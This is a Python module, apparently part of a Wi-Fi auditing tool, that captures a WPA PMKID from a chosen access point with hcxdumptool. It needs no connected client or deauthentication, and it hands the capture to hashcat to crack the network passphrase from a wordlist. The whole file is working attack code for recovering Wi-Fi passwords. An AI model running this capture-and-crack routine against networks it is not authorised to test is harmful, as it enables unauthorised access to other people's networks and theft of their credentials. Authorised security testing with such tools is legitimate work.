"""Clientless PMKID capture via hcxdumptool, cracked with hashcat (mode 22000).

Many APs hand out an RSN PMKID in the first EAPOL frame, so a PMKID can be
captured without any associated client and without a deauth -- faster and
quieter than waiting for a 4-way handshake. A PMKID can only be cracked with
hashcat (aircrack-ng cannot), so this path always uses the hashcat backend.

This is an I/O edge. EXPERIMENTAL: hcxdumptool 7.x manages the interface itself
and is sensitive to driver and version; the flags here target current releases
and the RTL8821AU is not guaranteed to work. If a call fails, check
`hcxdumptool -h` on the host.
"""
from __future__ import annotations

import logging
import shutil
import subprocess
from pathlib import Path

from . import hashcat
from .capture import WordSource
from .scan import AP

__all__ = ["available", "audit_target", "PmkidMissing"]

logger = logging.getLogger(__name__)

_CAPTURE_PREFIX = "pmkid"


class PmkidMissing(RuntimeError):
    """Raised when hcxdumptool (or the hashcat toolchain) is not installed."""


def available() -> bool:
    """True if hcxdumptool and the hashcat toolchain (for cracking) are present."""
    return bool(shutil.which("hcxdumptool")) and hashcat.available()


def _require() -> None:
    """Raise PmkidMissing unless the full PMKID toolchain is present."""
    if not shutil.which("hcxdumptool"):
        raise PmkidMissing("hcxdumptool not found; install hcxdumptool")
    if not hashcat.available():
        raise PmkidMissing("PMKID cracking needs hashcat + hcxtools")


def _bpf_filter(bssid: str) -> str:
    """A Berkeley Packet Filter expression limiting capture to one AP's frames,
    as hcxdumptool's --bpfc expects. The MAC is lower-case with no separators."""
    mac = bssid.replace(":", "").lower()
    return (f"wlan addr1 {mac} or wlan addr2 {mac} or wlan addr3 {mac} "
            "or type mgt subtype probereq")


def _write_filter(bssid: str, bpf_path: Path) -> None:
    """Compile the per-AP BPF with hcxdumptool --bpfc into `bpf_path`."""
    result = subprocess.run(["hcxdumptool", "--bpfc=" + _bpf_filter(bssid)],
                            check=False, capture_output=True)
    bpf_path.write_bytes(result.stdout)


def _capture(iface: str, bssid: str, channel: str, seconds: int) -> Path:
    """Capture PMKID/EAPOL frames for one AP to a pcapng, bounded to `seconds`.
    Returns the pcapng path. Raises PmkidMissing if hcxdumptool is absent."""
    pcapng = Path(f"{_CAPTURE_PREFIX}.pcapng")
    bpf = Path(f"{_CAPTURE_PREFIX}.bpf")
    _write_filter(bssid, bpf)
    logger.info("Capturing PMKID for %s on ch%s for up to %ds (hcxdumptool)",
                bssid, channel, seconds)
    try:
        proc = subprocess.Popen(
            ["hcxdumptool", "-i", iface, "-c", str(channel),
             f"--bpf={bpf}", "-w", str(pcapng)])
    except FileNotFoundError as exc:
        raise PmkidMissing("hcxdumptool not found; install hcxdumptool") from exc
    try:
        proc.wait(timeout=seconds)
    except subprocess.TimeoutExpired:
        proc.terminate()
    finally:
        if proc.poll() is None:
            proc.terminate()
        proc.wait()
    return pcapng


def audit_target(ap: AP, iface: str, source: WordSource, seconds: int) -> str | None:
    """Capture a PMKID for one AP and crack it with hashcat. Returns the
    passphrase, or None if no PMKID was captured or it was not found. Raises
    PmkidMissing if the toolchain is absent."""
    _require()
    pcapng = _capture(iface, ap.bssid, ap.channel, seconds)
    return hashcat.audit_capture(pcapng, source)
